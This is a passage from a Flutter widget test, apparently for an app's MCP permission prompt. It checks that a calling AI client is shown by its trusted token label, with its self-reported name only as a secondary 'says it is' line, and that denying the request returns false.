      expect(find.text(en.mcpOpenTitle('Cursor on this PC', 'db-01')), findsOneWidget);
      expect(find.text(en.mcpSaysItIs('Claude Code')), findsOneWidget);
      expect(en.mcpSaysItIs('Claude Code'), 'It says it is Claude Code');
      expect(find.textContaining('Claude Code'), findsOneWidget, reason: 'nowhere but in that line');
      expect(find.byKey(const ValueKey('ai-mark-cursor')), findsOneWidget);
      expect(find.byKey(const ValueKey('ai-mark-claude')), findsNothing);
      // (Where a question has no line of its own for it, a script's, the two stay in one name.)
      expect(en.mcpAppSaysItIs('Cursor on this PC', 'Claude Code'), 'Cursor on this PC (says it is Claude Code)');
      expect(mcpAppShown(en, request.caller), 'Cursor on this PC (says it is Claude Code)');
      await tester.tap(find.text(en.mcpDeny));
      await tester.pump(const Duration(milliseconds: 400));
      expect(await answer, isFalse);
      await takeDown(tester);

      final l10n = en;
      expect(mcpAppShown(l10n, const McpCaller(label: 'Cursor', tokenId: kTokenB)), 'Cursor');
      expect(mcpAppShown(l10n, const McpCaller(name: 'cursor')), 'cursor');
      expect(mcpAppShown(l10n, const McpCaller()), en.mcpUnknownApp);
      expect(mcpAppShown(l10n, const McpCaller.inApp()), kInAppAiName);
    });
  });
}
